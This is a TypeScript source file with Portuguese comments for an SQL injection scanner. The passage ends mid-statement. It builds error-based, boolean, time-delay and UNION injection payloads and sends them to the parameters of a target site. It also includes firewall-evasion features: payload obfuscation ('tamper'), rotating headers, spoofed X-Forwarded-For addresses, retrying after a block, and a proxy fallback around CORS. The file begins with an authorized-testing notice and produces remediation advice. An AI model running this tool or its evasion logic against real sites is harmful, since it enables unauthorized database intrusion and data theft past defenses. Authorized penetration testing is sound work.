// Motor de deteccao de SQL Injection.
// Uso autorizado apenas: o alvo precisa ser um site/sistema que voce tem autorizacao para testar.

export type SqliType = 'erro' | 'booleano' | 'tempo' | 'union' | 'aspas'

export type SqliLocation = 'query' | 'form' | 'cookie'

/** Forma de transporte das requisicoes. */
export type Transport = 'auto' | 'direto' | 'proxy'

export interface ScanOptions {
  method: 'GET' | 'POST'
  /** Parametros extras a serem testados (formato nome=valor). */
  extraParams: string[]
  /** Tipos de teste habilitados. */
  tests: SqliType[]
  timeoutMs: number
  /** Prefixo opcional de proxy CORS, ex.: https://proxy.exemplo/?url= */
  proxyPrefix: string
  /** Profundidade maxima de colunas testada no UNION. */
  maxColumns: number
  /** Modulo de evas��o (anti-WAF / anti-filtro). */
  bypass: BypassOptions
  /** 'auto' tenta direto e cai para o proxy quando o navegador bloqueia (CORS). */
  transport: Transport
  /** Endereco do proxy local (sqli-proxy.py) usado no modo proxy/auto. */
  proxyUrl: string
}

/** Tecnicas de ofuscacao de payload (equivalentes aos tamper scripts do sqlmap). */
export type TamperMode =
  | 'comentarios'
  | 'case'
  | 'espacos'
  | 'urlencode'
  | 'unicode'
  | 'concatenacao'

export interface BypassOptions {
  /** Liga o modulo de evasao. */
  enabled: boolean
  /** Alterna perfis de cabecalhos a cada requisicao (X-Forwarded-For, Accept-Language, etc). */
  rotateHeaders: boolean
  /** Envia cabecalhos de proxy (X-Forwarded-For / X-Real-IP / X-Originating-IP). */
  forwardedFor: boolean
  /** Aplica ofuscacao de payload quando a requisicao e bloqueada. */
  tamper: TamperMode[]
  /** Repete a requisicao com outra combinacao quando o alvo bloqueia. */
  retryOnBlock: boolean
  /** Numero maximo de tentativas extras por payload. */
  maxRetries: number
  /** Intervalo base entre requisicoes (ms). */
  delayMs: number
  /** Aleatoriedade somada ao intervalo (ms). */
  jitterMs: number
  /** Respeita o cabecalho Retry-After quando presente. */
  respectRetryAfter: boolean
}

export const TAMPERS: { id: TamperMode; label: string; descricao: string }[] = [
  { id: 'comentarios', label: 'Inserir comentarios inline', descricao: 'Quebra palavras-chave com /* ... */ para enganar filtros de assinatura.' },
  { id: 'case', label: 'Variar caixa das palavras-chave', descricao: 'Alterna AND/OR/UNION/SLEEP entre maiusculas e minusculas.' },
  { id: 'espacos', label: 'Espacamento aleatorio', descricao: 'Substitui espacos por sequencias aleatorias.' },
  { id: 'urlencode', label: 'URL encoding', descricao: 'Codifica o payload em percent-encoding.' },
  { id: 'unicode', label: 'Unicode escape', descricao: 'Troca aspas por %u0027 e palavras-chave por escapes unicode.' },
  { id: 'concatenacao', label: 'Concatenacao de strings', descricao: 'Usa || para unir literais em vez de AND/OR.' },
]

/** Perfis de cabecalhos usados na rotacao anti-WAF. */
const HEADER_PROFILES: Record<string, string>[] = [
  {
    Accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    'Accept-Language': 'pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
  },
  {
    Accept: 'application/json,text/plain,*/*',
    'Accept-Language': 'en-US,en;q=0.9',
    'X-Requested-With': 'XMLHttpRequest',
  },
  {
    Accept: '*/*',
    'Accept-Language': 'en-GB,en;q=0.8',
    'Cache-Control': 'max-age=0',
  },
  {
    Accept: 'text/html;q=0.9,*/*;q=0.8',
    'Accept-Encoding': 'gzip, deflate, br',
    'Upgrade-Insecure-Requests': '1',
  },
]

/** Assinaturas de WAF/firewall detectaveis na resposta. */
const WAF_SIGNATURES: { re: RegExp; nome: string }[] = [
  { re: /cloudflare/i, nome: 'Cloudflare' },
  { re: /cf-ray/i, nome: 'Cloudflare' },
  { re: /akamai|akamaighost/i, nome: 'Akamai' },
  { re: /sucuri|cloudserver|x-sucuri/i, nome: 'Sucuri' },
  { re: /incapsula|incap_ses|x-iinfo/i, nome: 'Imperva/Incapsula' },
  { re: /mod_security|modsecurity|libwww-perl/i, nome: 'ModSecurity' },
  { re: /wordfence/i, nome: 'Wordfence (WPS)' },
  { re: /wordpress|wp-content|wp-login|wordpress_logged_in/i, nome: 'WordPress' },
  { re: /f5bigip|bigip/i, nome: 'F5 BIG-IP' },
  { re: /barracuda|fortiweb|fortinet/i, nome: 'FortiWeb / Barracuda' },
  { re: /netscaler|citrix/i, nome: 'NetScaler' },
  { re: /awswaf|aws-waf/i, nome: 'AWS WAF' },
  { re: /reblaze/i, nome: 'Reblaze' },
  { re: /wallarm/i, nome: 'Wallarm' },
]

/** Mensagens tipicas de bloqueio (firewall/WAF/IDS). */
const BLOCK_SIGNATURES =
  /blocked|forbidden|access denied|request blocked|security check|bot detection|captcha|cf-error|not acceptable|your request has been blocked|waf|denied by|policy violation|rate limit/i

/** Status HTTP normalmente usados para bloquear varredura. */
const BLOCK_STATUS = [401, 403, 406, 407, 429, 503]

export interface Probe {
  url: string
  status: number
  body: string
  length: number
  timeMs: number
  headers: Record<string, string>
  error?: string
  /** Como a requisicao foi feita. */
  via?: 'direto' | 'proxy'
}

export type Severity = 'baixa' | 'media' | 'alta' | 'critica'

export type RiskLevel = 'baixo' | 'moderado' | 'alto' | 'critico'

export interface Finding {
  id: string
  parameter: string
  location: SqliLocation
  type: SqliType
  severity: Severity
  /** Pontuacao de risco de 0 a 10 (escala CVSS-like). */
  score: number
  /** Impacto tecnico e de negocio em linguagem de relatorio. */
  impact: string
  /** Recomendacao de correcao. */
  remediation: string
  confidence: number
  payload: string
  evidence: string
  dbms?: string
  columns?: number
  requests: number
}

export interface RiskSummary {
  /** Nota final do alvo (0 a 10). */
  score: number
  level: RiskLevel
  counts: Record<Severity, number>
  /** Maior nota por parametro afetado. */
  hotspots: { parameter: string; score: number; severity: Severity; type: SqliType }[]
  /** Resumo executivo pronto para apresentacao. */
  executive: string
}

export interface ScanReport {
  target: string
  startedAt: string
  durationMs: number
  parameters: { name: string; location: SqliLocation; value: string }[]
  findings: Finding[]
  requests: number
  blocked: number
  waf: string[]
  notes: string[]
  /** Transporte efetivamente usado: direto (navegador) ou proxy (servidor). */
  transportUsed: 'direto' | 'proxy' | 'nenhum'
  /** Resumo de gravidade do alvo. */
  risk: RiskSummary
}

const ERROR_SIGNATURES: { re: RegExp; dbms: string }[] = [
  { re: /you have an error in your sql syntax|mysql_fetch|mysqli?_num_rows|com\.mysql\.jdbc|mariadb/i, dbms: 'MySQL/MariaDB' },
  { re: /postgresql|pg_query|pg_sleep|unterminated quoted|string_agg/i, dbms: 'PostgreSQL' },
  { re: /ORA-\d{5}|oracle error|quoted string not properly terminated/i, dbms: 'Oracle' },
  { re: /microsoft ole db provider for sql server|unclosed quotation mark|sqlexception|sqlserver/i, dbms: 'SQL Server' },
  { re: /sqlite\/jdbcdriver|sqlite3\.operationalerror|near "[^"]*": syntax error/i, dbms: 'SQLite' },
  { re: /db2 sql error|sqlcode=-?\d+/i, dbms: 'DB2' },
]

const TRUE_MARKERS = ['and 1=1', 'and 1=2', 'or 1=1', 'or 1=2']

function sleep(ms: number) {
  return new Promise((r) => setTimeout(r, ms))
}

function randomSuffix() {
  return Math.floor(Math.random() * 100000)
}

/** Aplica o proxy opcional a URL. */
export function withProxy(url: string, prefix: string) {
  if (!prefix.trim()) return url
  const p = prefix.trim()
  return p.includes('{url}')
    ? p.replace('{url}', encodeURIComponent(url))
    : p + encodeURIComponent(url)
}

/** Detecta WAF/firewall na resposta a partir de cabecalhos e corpo. */
export function detectWaf(probe: Probe): string[] {
  const found = new Set<string>()
  const headerBlob = Object.entries(probe.headers ?? {})
    .map(([k, v]) => `${k}: ${v}`)
    .join('\n')
  const blob = `${headerBlob}\n${probe.body.slice(0, 4000)}`
  for (const sig of WAF_SIGNATURES) {
    if (sig.re.test(blob)) found.add(sig.nome)
  }
  return [...found]
}

/** Verdadeiro quando a resposta parece bloqueio de WAF/firewall. */
export function looksBlocked(probe: Probe): boolean {
  if (!probe.status) return false
  if (BLOCK_STATUS.includes(probe.status)) return true
  return BLOCK_SIGNATURES.test(probe.body.slice(0, 2000))
}

/** Aplica as tecnicas de ofuscacao (tamper) ao payload. */
export function tamperPayload(payload: string, modes: TamperMode[]): string {
  let out = payload
  if (modes.includes('comentarios')) {
    out = out.replace(/\b(AND|OR|UNION|SELECT|SLEEP|WAITFOR|ORDER)\b/gi, (m) => `/*${Math.random().toString(36).slice(2, 7)}*/${m}`)
    out = out.replace(/\s+/g, (m) => (m === ' ' ? ' /*x*/ ' : m))
  }
  if (modes.includes('case')) {
    out = out.replace(/\b(AND|OR|UNION|SELECT|SLEEP|WAITFOR|FROM|WHERE)\b/gi, (m) =>
      Math.random() > 0.5 ? m.toUpperCase() : m.toLowerCase(),
    )
  }
  if (modes.includes('espacos')) {
    out = out.replace(/ /g, () => ' '.repeat(1 + Math.floor(Math.random() * 3)))
  }
  if (modes.includes('unicode')) {
    out = out.replace(/'/g, '%u0027').replace(/"/g, '%u0022')
    out = out.replace(/\b(AND|OR)\b/gi, (m) => `/*!${m}*/`)
  }
  if (modes.includes('concatenacao')) {
    out = out.replace(/\bAND\b/gi, "||'a'='a' AND ").replace(/\bOR\b/gi, "||'a'='a' OR ")
  }
  if (modes.includes('urlencode')) {
    out = encodeURIComponent(out)
  }
  return out
}

/** Monta os cabecalhos do perfil de evasao. */
export function buildHeaders(
  bypass: BypassOptions,
  method: 'GET' | 'POST',
  index: number,
): Record<string, string> {
  const headers: Record<string, string> = {}
  if (bypass.enabled && bypass.rotateHeaders) {
    Object.assign(headers, HEADER_PROFILES[index % HEADER_PROFILES.length])
  } else {
    headers.Accept = 'text/html,application/xhtml+xml,*/*'
  }
  if (method === 'POST') headers['Content-Type'] = 'application/x-www-form-urlencoded'
  if (bypass.enabled && bypass.forwardedFor) {
    const ip = `${10 + Math.floor(Math.random() * 200)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${1 + Math.floor(Math.random() * 254)}`
    headers['X-Forwarded-For'] = ip
    headers['X-Real-IP'] = ip
    headers['X-Originating-IP'] = ip
    headers['X-Forwarded-Host'] = 'localhost'
    headers['X-Forwarded-Proto'] = 'http'
  }
  return headers
}

export interface TransportConfig {
  mode: Transport
  proxyUrl: string
}

/** Envia a requisicao pelo proxy local (sqli-proxy.mjs), que roda fora do navegador. */
async function probeViaProxy(
  cfg: TransportConfig,
  url: string,
  method: 'GET' | 'POST',
  body: string | null,
  timeoutMs: number,
  headers: Record<string, string>,
): Promise<Probe> {
  const controller = new AbortController()
  const timer = setTimeout(() => controller.abort(), timeoutMs + 3000)
  const started = performance.now()
  try {
    const res = await fetch(cfg.proxyUrl, {
      method: 'POST',
      signal: controller.signal,
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url, method, headers, body, timeoutMs }),
    })
    const data = (await res.json()) as {
      status?: number
      body?: string
      headers?: Record<string, string>
      timeMs?: number
      error?: string
    }
    const text = data.body ?? ''
    return {
      url,
      status: data.status ?? 0,
      body: text,
      length: text.length,
      timeMs: data.timeMs ?? Math.round(performance.now() - started),
      headers: data.headers ?? {},
      error: data.error,
      via: 'proxy',
    }
  } catch (err) {
    const message = err instanceof Error ? err.message : String(err)
    return {
      url,
      status: 0,
      body: '',
      length: 0,
      timeMs: Math.round(performance.now() - started),
      headers: {},
      error: `proxy indisponivel (${message}). Rode "node sqli-proxy.mjs" ou use o modo direto.`,
      via: 'proxy',
    }
  } finally {
    clearTimeout(timer)
  }
}

/** Executa uma requisicao e mede tempo/length. */
export async function probe(
  url: string,
  method: 'GET' | 'POST',
  body: string | null,
  timeoutMs: number,
  headers?: Record<string, string>,
  transport?: TransportConfig,
): Promise<Probe> {
  const cfg: TransportConfig = transport ?? { mode: 'direto', proxyUrl: '' }
  if (cfg.mode === 'proxy') {
    return probeViaProxy(cfg, url, method, body, timeoutMs, headers ?? {})
  }
  const controller = new AbortController()
  const timer = setTimeout(() => controller.abort(), timeoutMs)
  const started = performance.now()
  try {
    const res = await fetch(url, {
      method,
      body: body ?? undefined,
      redirect: 'follow',
      signal: controller.signal,
      headers: headers ?? (body
        ? { 'Content-Type': 'application/x-www-form-urlencoded', Accept: 'text/html,application/xhtml+xml,*/*' }
        : { Accept: 'text/html,application/xhtml+xml,*/*' }),
    })
    const text = await res.text()
    const headerMap: Record<string, string> = {}
    res.headers.forEach((v, k) => {
      headerMap[k] = v
    })
    return {
      url,
      status: res.status,
      body: text,
      length: text.length,
      timeMs: Math.round(performance.now() - started),
      headers: headerMap,
      via: 'direto',
    }
  } catch (err) {
    const message = err instanceof Error ? err.message : String(err)
    const erro = /abort/i.test(message)
      ? `timeout apos ${timeoutMs}ms`
      : /failed to fetch|networkerror|load failed/i.test(message)
        ? 'bloqueado pelo navegador (CORS) ou host inacessivel'
        : message
    // Modo automatico: quando o navegador bloqueia por CORS, refaz pelo proxy local.
    if (cfg.mode === 'auto' && cfg.proxyUrl.trim() && !/timeout/i.test(erro)) {
      return probeViaProxy(cfg, url, method, body, timeoutMs, headers ?? {})
    }
    return { url, status: 0, body: '', length: 0, timeMs: Math.round(performance.now() - started), headers: {}, error: erro, via: 'direto' }
  } finally {
    clearTimeout(timer)
  }
}

/** Extrai os parametros de query da URL. */
export function queryParams(url: string): { name: string; value: string }[] {
  try {
    const u = new URL(url)
    return [...u.searchParams.entries()].map(([name, value]) => ({ name, value }))
  } catch {
    return []
  }
}

/** Extrai formularios e inputs do HTML para discovering parametros POST. */
export function parseForms(html: string): { action: string; method: string; params: string[] }[] {
  const forms: { action: string; method: string; params: string[] }[] = []
  const formRe = /<form\b([^>]*)>([\s\S]*?)<\/form>/gi
  let m: RegExpExecArray | null
  while ((m = formRe.exec(html)) !== null) {
    const attrs = m[1] ?? ''
    const inner = m[2] ?? ''
    const action = /action=["']([^"']+)["']/i.exec(attrs)?.[1] ?? ''
    const method = (/method=["']([^"']+)["']/i.exec(attrs)?.[1] ?? 'get').toLowerCase()
    const params: string[] = []
    const inputRe = /<(?:input|textarea|select)\b([^>]*)>/gi
    let i: RegExpExecArray | null
    while ((i = inputRe.exec(inner)) !== null) {
      const name = /name=["']([^"']+)["']/i.exec(i[1] ?? '')?.[1]
      if (name) params.push(name)
    }
    forms.push({ action, method, params: [...new Set(params)] })
  }
  return forms
}

/** Similaridade simples entre duas respostas (0 a 1). */
export function similarity(a: Probe, b: Probe): number {
  if (!a.length && !b.length) return 1
  const min = Math.min(a.length, b.length)
  const max = Math.max(a.length, b.length)
  const ratio = min / max
  const sa = new Set(a.body.slice(0, 4000).split(/\s+/))
  const sb = new Set(b.body.slice(0, 4000).split(/\s+/))
  let inter = 0
  sa.forEach((t) => {
    if (sb.has(t)) inter++
  })
  const jaccard = sa.size + sb.size === 0 ? 1 : inter / (sa.size + sb.size)
  return ratio * 0.5 + jaccard * 0.5
}

export function detectDbms(body: string): string | undefined {
  for (const sig of ERROR_SIGNATURES) {
    if (sig.re.test(body)) return sig.dbms
  }
  return undefined
}

function errorSnippet(body: string): string | undefined {
  for (const sig of ERROR_SIGNATURES) {
    const found = sig.re.exec(body)
    if (found) {
      const idx = body.toLowerCase().indexOf(found[0].toLowerCase())
      return body.slice(Math.max(0, idx - 80), idx + 160).replace(/\s+/g, ' ').trim()
    }
  }
  return undefined
}

/** Pontuacao base (0 a 10) por tipo de injecao confirmada. */
const SCORE_BASE: Record<SqliType, number> = {
  erro: 9.3,
  union: 9.8,
  booleano: 7.5,
  tempo: 6.8,
  aspas: 5.5,
}

function severityFromScore(score: number): Severity {
  if (score >= 9) return 'critica'
  if (score >= 7) return 'alta'
  if (score >= 4) return 'media'
  return 'baixa'
}

export function severityFor(type: SqliType): Severity {
  return severityFromScore(SCORE_BASE[type])
}

/** Impacto tecnico e de negocio de cada tipo de injecao. */
const IMPACT: Record<SqliType, string> = {
  erro: 'O banco de dados devolve mensagens de erro ao cliente, expondo detalhes do schema, tabelas e colunas. Permite enumeracao da estrutura do banco e, com payload ajustada, leitura ou alteracao de dados.',
  union: 'O UNION SELECT injeta colunas controladas na resposta. Confirma leitura direta de qualquer tabela do banco, incluindo dados de usuarios, credenciais e informacoes financeiras.',
  booleano: 'A condicao booleana altera o resultado da consulta, permitindo extrair dados bit a bit por respostas diferentes. O impacto chega a leitura completa do banco sem exigir erro visivel.',
  tempo: 'A funcao de espera no banco permite responder a comandos SQL com base no tempo de resposta, abrindo caminho para extracao de dados e comandos mais invasivos.',
  aspas: 'Aspas ou aspas duplas quebram a consulta. A base para outros ataques e normalmente o inicio de um erro de banco controlavel pelo atacante.',
}

const REMEDIATION: Record<SqliType, string> = {
  erro: 'Use consultas parametrizadas (prepared statements) em todas as entradas, desative a exibicao de erros em producao (mysqli_report, display_errors=Off, log em arquivo) e aplique usuario de banco com privilegios minimos.',
  union: 'Adote consultas parametrizadas, valide e converta tipos no servidor, restrinja o usuario do banco e limpe a resposta com allowlist de campos retornados.',
  booleano: 'Substitua concatenacao de strings por prepared statements e aplique validacao de tipo no backend, com lista de valores permitidos.',
  tempo: 'Parametrize as consultas, limite o tempo de execucao no pool de conexoes e restrinja funcoes de espera para o usuario do banco.',
  aspas: 'Escape corretamente os dados ou, de preferencia, use prepared statements para todo valor vindo do usuario.',
}

/** Calcula a pontuacao final do achado (CVSS-like de 0 a 10). */
export function scoreFinding(type: SqliType, confidence: number, extra = 0): number {
  const base = SCORE_BASE[type]
  const penalty = 1 - Math.min(1, Math.max(0, confidence)) / 100
  const score = base * (1 - penalty * 0.35) + extra
  return Math.round(Math.min(10, Math.max(0, score)) * 10) / 10
}

/** Nivel de risco agregado do alvo. */
export function riskLevel(score: number): RiskLevel {
  if (score >= 9) return 'critico'
  if (score >= 7) return 'alto'
  if (score >= 4) return 'moderado'
  return 'baixo'
}

/** Monta o resumo de gravidade do alvo a partir dos achados. */
export function summarizeRisk(findings: Finding[], target: string): RiskSummary {
  const counts: Record<Severity, number> = { baixa: 0, media: 0, alta: 0, critica: 0 }
  findings.forEach((f) => {
    counts[f.severity]++
  })
  const hotspots = [...findings]
    .sort((a, b) => b.score - a.score)
    .map((f) => ({ parameter: f.parameter, score: f.score, severity: f.severity, type: f.type }))
  const score =
    findings.length === 0
      ? 0
      : Math.round(
          Math.min(10, Math.max(...findings.map((f) => f.score)) + 0.3 * (findings.length - 1)) * 10,
        ) / 10
  const level = riskLevel(score)
  const resumoNivel =
    level === 'critico'
      ? 'risco critico, exige correcao imediata'
      : level === 'alto'
        ? 'risco alto, correcao prioritaria'
        : level === 'moderado'
          ? 'risco moderado, corrigir no ciclo normal de seguranca'
          : findings.length
            ? 'risco baixo, manter monitorizacao'
            : 'sem vulnerabilidade de SQL Injection confirmada'
  const executive = `Alvo ${target}: ${findings.length} injecao(oes) SQL confirmada(s) (${counts.critica} critica(s), ${counts.alta} alta(s), ${counts.media} media(s), ${counts.baixa} baixa(s)). Nota de risco ${score.toFixed(1)}/10 (${level}) - ${resumoNivel}.`
  return { score, level, counts, hotspots, executive }
}

export interface ParamTarget {
  name: string
  value: string
  location: SqliLocation
  /** URL completa quando o parametro esta na query. */
  baseUrl: string
  /** Corpo POST quando aplicavel. */
  bodyTemplate?: string
}

export function buildUrl(baseUrl: string, name: string, value: string): string {
  const u = new URL(baseUrl)
  u.searchParams.set(name, value)
  return u.toString()
}

export function buildBody(template: string, name: string, value: string): string {
  const params = new URLSearchParams(template)
  params.set(name, value)
  return params.toString()
}

function isNumeric(value: string) {
  return /^-?\d+(\.\d+)?$/.test(value.trim())
}

/** Payloads por contexto. */
export function payloadsFor(value: string, type: SqliType, suffix: string) {
  const num = isNumeric(value)
  switch (type) {
    case 'aspas':
      return [`'${suffix}`, `"${suffix}`]
    case 'erro':
      return num
        ? [`${value}${suffix}`, `${value}'${suffix}`]
        : [`'${suffix}`, `") ${suffix}`, `') ${suffix}`]
    case 'booleano':
      return num
        ? [`${value} AND 1=1${suffix}`, `${value} AND 1=2${suffix}`, `${value} OR 1=1${suffix}`]
        : [`' AND 1=1${suffix}`, `' AND 1=2${suffix}`, `' OR '1'='1${suffix}`]
    case 'tempo':
      return num
        ? [
            `${value}; SELECT SLEEP(5)${suffix}`,
            `${value}; SELECT pg_sleep(5)${suffix}`,
            `${value}; WAITFOR DELAY '0:0:5'${suffix}`,
          ]
        : [
            `' AND SLEEP(5)${suffix}`,
            `'; SELECT pg_sleep(5);${suffix}`,
            `'; WAITFOR DELAY '0:0:5';${suffix}`,
          ]
    case 'union':
      return []
  }
}

export interface ScanContext {
  report: ScanReport
  options: ScanOptions
  onProgress?: (msg: string) => void
  /** Contador de requisicoes ja enviadas (usado para aplicar intervalo). */
  sent: number
}

async function requestFor(
  ctx: ScanContext,
  target: ParamTarget,
  value: string,
  opts?: { tamper?: boolean; attempt?: number },
): Promise<Probe> {
  const { options } = ctx
  const bypass = options.bypass
  const attempt = opts?.attempt ?? 0
  const raw =
    opts?.tamper && bypass.tamper.length ? tamperPayload(value, bypass.tamper) : value
  const retryValue =
    bypass.tamper.length ? tamperPayload(value, bypass.tamper) : value
  const method = target.location === 'query' ? 'GET' : 'POST'

  // Intervalo entre requisicoes (rate limit).
  if (bypass.enabled && ctx.sent > 0) {
    const wait = bypass.delayMs + Math.floor(Math.random() * Math.max(1, bypass.jitterMs))
    if (wait > 0) await sleep(wait)
  }
  ctx.sent++

  const headers = buildHeaders(bypass, method, attempt)
  const transport: TransportConfig = { mode: options.transport, proxyUrl: options.proxyUrl }
  let res: Probe
  if (target.location === 'query') {
    const url = withProxy(buildUrl(target.baseUrl, target.name, raw), options.proxyPrefix)
    res = await probe(url, 'GET', null, options.timeoutMs, headers, transport)
  } else {
    const payload = buildBody(target.bodyTemplate ?? '', target.name, raw)
    res = await probe(target.baseUrl, 'POST', payload, options.timeoutMs, headers, transport)
  }
  if (res.via) ctx.report.transportUsed = res.via

  // Bloqueio detectado: contorna e repete.
  if (bypass.enabled && bypass.retryOnBlock && looksBlocked(res) && attempt < bypass.maxRetries) {
    ctx.report.blocked++
    const waf = detectWaf(res)
    waf.forEach((w) => {
      if (!ctx.report.waf.includes(w)) ctx.report.waf.push(w)
    })
    ctx.onProgress?.(
      `[bypass] resposta ${res.status} bloqueada${waf.length ? ` (${waf.join(', ')})` : ''}: tentando variante ${attempt + 2}/${bypass.maxRetries + 1}...`,
    )
    let wait = bypass.delayMs + Math.floor(Math.random() * Math.max(1, bypass.jitterMs))
    if (bypass.respectRetryAfter) {
      const ra = Number(res.headers?.['retry-after'])
      if (Number.isFinite(ra) && ra > 0) wait = Math.max(wait, ra * 1000)
    }
    if (wait > 0) await sleep(wait)
    ctx.sent++
    const nextHeaders = buildHeaders(bypass, method, attempt + 1)
    if (target.location === 'query') {
      const url = withProxy(buildUrl(target.baseUrl, target.name, retryValue), options.proxyPrefix)
      res = await probe(url, 'GET', null, options.timeoutMs, nextHeaders, transport)
    } else {
      const payload = buildBody(target.bodyTemplate ?? '', target.name, retryValue)
      res = await probe(target.baseUrl, 'POST', payload, options.timeoutMs, nextHeaders, transport)
    }
    if (res.via) ctx.report.transportUsed = res.via
  } else if (looksBlocked(res)) {
    ctx.report.blocked++
    detectWaf(res).forEach((w) => {
      if (!ctx.report.waf.includes(w)) ctx.report.waf.push(w)
    })
  }

  detectWaf(res).forEach((w) => {
    if (!ctx.report.waf.includes(w)) ctx.report.waf.push(w)
  })
  return res
}

/** Testa um parametro com todas as categorias selecionadas. */
export async function testParameter(ctx: ScanContext, target: ParamTarget): Promise<Finding[]> {
  const findings: Finding[] = []
  const { options } = ctx
  let requests = 0

  const suffix = `/*${randomSuffix()}*/`
  const baseline = await requestFor(ctx, target, target.value)
  requests++
  ctx.onProgress?.(`[${target.name}] baseline: status ${baseline.status}, ${baseline.length} bytes`)

  if (baseline.error && baseline.status === 0) {
    ctx.report.notes.push(
      `Nao foi possivel acessar "${target.name}": ${baseline.error}. Verifique CORS/proxy ou a URL do alvo.`,
    )
    return findings
  }

  const push = (f: Omit<Finding, 'id' | 'requests' | 'score' | 'severity' | 'impact' | 'remediation'>) => {
    const score = scoreFinding(f.type, f.confidence)
    findings.push({
      ...f,
      id: `${target.name}-${f.type}-${findings.length}`,
      score,
      severity: severityFromScore(score),
      impact: IMPACT[f.type],
      remediation: REMEDIATION[f.type],
      requests,
    })
  }

  for (const type of options.tests) {
    if (type === 'union') continue
    const payloads = payloadsFor(target.value, type, suffix)
    for (const payload of payloads) {
      const res = await requestFor(ctx, target, payload)
      requests++
      ctx.onProgress?.(`[${target.name}] ${type}: ${payload.slice(0, 40)} -> ${res.status}/${res.length}b/${res.timeMs}ms`)

      if (type === 'aspas') {
        const dbms = detectDbms(res.body)
        if (dbms) {
          push({
            parameter: target.name,
            location: target.location,
            type: 'erro',
            confidence: 90,
            payload,
            evidence: errorSnippet(res.body) ?? `Mensagem de erro de banco (${dbms})`,
            dbms,
          })
          break
        }
        continue
      }

      if (type === 'erro') {
        const dbms = detectDbms(res.body)
        if (dbms) {
          push({
            parameter: target.name,
            location: target.location,
            type: 'erro',
            confidence: 95,
            payload,
            evidence: errorSnippet(res.body) ?? `Erro de SQL (${dbms})`,
            dbms,
          })
          break
        }
        continue
      }

      if (type === 'booleano') {
        const [t, f] = payloads
        const resT = res
        if (!/1=1/i.test(payload)) continue
        const resF = await requestFor(ctx, target, f)
        requests++
        const simTrue = similarity(baseline, resT)
        const simFalse = similarity(baseline, resF)
        if (simTrue > 0.85 && simFalse < 0.7 && Math.abs(resT.length - resF.length) > 0) {
          push({
            parameter: target.name,
            location: target.location,
            type: 'booleano',
            confidence: Math.round(Math.min(95, 55 + (simTrue - simFalse) * 60)),
            payload: `${t}  |  ${f}`,
            evidence: `Resposta TRUE identica ao normal (${(simTrue * 100).toFixed(0)}%); resposta FALSE divergente (${(simFalse * 100).toFixed(0)}%, ${resF.length} bytes vs ${resT.length} bytes).`,
            dbms: detectDbms(resF.body),
          })
          break
        }
        continue
      }

      if (type === 'tempo') {
        const delay = baseline.timeMs + 4000
        if (res.timeMs >= delay && res.timeMs > 3000) {
          push({
            parameter: target.name,
            location: target.location,
            type: 'tempo',
            confidence: 85,
            payload,
            evidence: `Resposta demorou ${res.timeMs}ms (baseline ${baseline.timeMs}ms).`,
          })
          break
        }
      }
    }
  }

  // UNION: descobre numero de colunas via ORDER BY e depois testa UNION SELECT NULL...
  if (options.tests.includes('union')) {
    let columns = 0
    for (let n = 1; n <= options.maxColumns; n++) {
      const payload = isNumeric(target.value)
        ? `${target.value} ORDER BY ${n}${suffix}`
        : `' ORDER BY ${n}${suffix}`
      const res = await requestFor(ctx, target, payload)
      requests++
      const dbms = detectDbms(res.body)
      if (res.status >= 500 || dbms) {
        columns = n - 1
        break
      }
    }
    if (columns > 0) {
      const nulls = Array.from({ length: columns }, () => 'NULL').join(',')
      const payload = isNumeric(target.value)
        ? `${target.value} UNION SELECT ${nulls}${suffix}`
        : `' UNION SELECT ${nulls}${suffix}`
      const res = await requestFor(ctx, target, payload)
      requests++
      if (res.status < 400 && similarity(res, baseline) > 0.6) {
        push({
          parameter: target.name,
          location: target.location,
          type: 'union',
          confidence: 85,
          payload,
          evidence: `UNION com ${columns} colunas aceito (HTTP ${res.status}, ${res.length} bytes).`,
          columns,
          dbms: detectDbms(res.body),
        })
      }
    }
  }

  findings.forEach((f) => (f.requests = requests))
  return findings
}

/** Executa o scan completo. */
export async function runScan(
  targetUrl: string,
  options: ScanOptions,
  onProgress?: (msg: string) => void,
): Promise<ScanReport> {
  const started = Date.now()
  const report: ScanReport = {
    target: targetUrl,
    startedAt: new Date(started).toISOString(),
    durationMs: 0,
    parameters: [],
    findings: [],
    requests: 0,
    blocked: 0,
    waf: [],
    notes: [],
    transportUsed: 'nenhum',
    risk: summarizeRisk([], targetUrl),
  }
  const ctx: ScanContext = { report, options, onProgress, sent: 0 }

  const normalized = /^https?:\/\//i.test(targetUrl) ? targetUrl : `https://${targetUrl}`
  const targets: ParamTarget[] = []
  const qp = queryParams(normalized)
  qp.forEach((p) => {
    targets.push({ name: p.name, value: p.value, location: 'query', baseUrl: normalized })
    report.parameters.push({ name: p.name, location: 'query', value: p.value })
  })

  options.extraParams.forEach((raw) => {
    const [name, ...rest] = raw.split('=')
    if (!name?.trim()) return
    const value = rest.join('=')
    targets.push({ name: name.trim(), value, location: 'query', baseUrl: normalized })
    report.parameters.push({ name: name.trim(), location: 'query', value })
  })

  // Descoberta de formularios (POST) na pagina inicial.
  if (options.method === 'POST') {
    const page = await probe(withProxy(normalized, options.proxyPrefix), 'GET', null, options.timeoutMs, undefined, {
      mode: options.transport,
      proxyUrl: options.proxyUrl,
    })
    report.requests++
    if (page.via) report.transportUsed = page.via
    if (!page.error && page.body) {
      parseForms(page.body).forEach((form) => {
        const action = form.action ? new URL(form.action, normalized).toString() : normalized
        const template = form.params.map((p) => `${p}=`).join('&')
        form.params.forEach((p) => {
          const key = `${new URL(action).pathname}::${p}`
          if (report.parameters.some((x) => x.name === key)) return
          targets.push({ name: p, value: '', location: 'form', baseUrl: action, bodyTemplate: template })
          report.parameters.push({ name: key, location: 'form', value: '' })
        })
      })
    }
  }

  if (!targets.length) {
    report.notes.push('Nenhum parametro encontrado. Informe parametros extras no formato nome=valor.')
    report.durationMs = Date.now() - started
    report.risk = summarizeRisk([], normalized)
    return report
  }

  for (const target of targets) {
    onProgress?.(`Testando parametro "${target.name}" (${target.location})...`)
    const findings = await testParameter(ctx, target)
    report.findings.push(...findings)
    report.requests += findings.reduce((acc, f) => acc + f.requests, 0)
  }

  report.durationMs = Date.now() - started
  report.risk = summarizeRisk(report.findings, normalized)
  if (report.transportUsed === 'proxy') {
    report.notes.push(
      'As requisicoes foram feitas pelo proxy local (fora do navegador), entao alvos sem CORS liberado funcionam normalmente.',
    )
  }
  if (report.waf.length) {
    report.notes.push(
